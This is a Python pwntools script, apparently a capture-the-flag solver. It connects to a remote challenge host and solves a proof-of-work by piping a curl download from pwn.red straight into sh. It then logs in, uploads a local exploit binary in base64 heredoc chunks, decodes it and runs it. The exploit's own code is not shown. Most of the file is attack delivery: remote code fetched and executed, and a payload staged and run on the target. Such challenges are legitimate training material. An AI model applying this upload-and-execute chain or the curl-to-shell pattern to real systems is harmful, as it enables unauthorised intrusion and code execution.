#!/usr/bin/env python3
from pwn import *
import subprocess
import gzip
import base64

context.log_level = 'info'

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    result = subprocess.run(
        ["sh", "-c", f"curl -sSfL https://pwn.red/pow | sh -s {challenge}"],
        capture_output=True, text=True, timeout=120
    )
    return result.stdout.strip()

# Read and compress exploit
with open("exploit2", "rb") as f:
    exploit_data = f.read()

compressed = gzip.compress(exploit_data)
encoded = base64.b64encode(compressed).decode()
log.info(f"Exploit: {len(exploit_data)} bytes, encoded: {len(encoded)} bytes")

# Connect
io = remote(HOST, PORT)

# Handle PoW
io.recvuntil(b"sh -s ")
challenge = io.recvuntil(b"\n").decode().strip()
log.info(f"PoW challenge: {challenge}")
io.recvuntil(b"solution: ")

solution = solve_pow(challenge)
log.info(f"PoW solution: {solution[:50]}...")
io.sendline(solution.encode())

# Wait for login
io.recvuntil(b"login: ", timeout=120)
log.info("Got login prompt")

io.sendline(b"ctf")
io.recvuntil(b"$ ")
log.info("Logged in as ctf")

# Transfer exploit using heredoc
io.sendline(b"cd /tmp")
io.recvuntil(b"$ ")

# Transfer in chunks
chunk_size = 512
chunks = [encoded[i:i+chunk_size] for i in range(0, len(encoded), chunk_size)]
log.info(f"Transferring {len(chunks)} chunks...")

io.sendline(b"cat > /tmp/exp.b64 << 'EXPLOIT_EOF'")
for i, chunk in enumerate(chunks):
    io.sendline(chunk.encode())
    if i % 100 == 0:
        log.info(f"Sent chunk {i}/{len(chunks)}")
io.sendline(b"EXPLOIT_EOF")
io.recvuntil(b"$ ", timeout=30)
log.info("Transfer complete")

# Decode and run
io.sendline(b"base64 -d /tmp/exp.b64 | gunzip > /tmp/exploit && chmod +x /tmp/exploit")
io.recvuntil(b"$ ")

io.sendline(b"ls -la /tmp/exploit")
io.recvuntil(b"$ ")

log.info("Running exploit...")
io.sendline(b"/tmp/exploit 2>&1")
io.recvuntil(b"$ ", timeout=60)

# Print output
print(io.recvall(timeout=5).decode(errors='ignore'))

io.close()
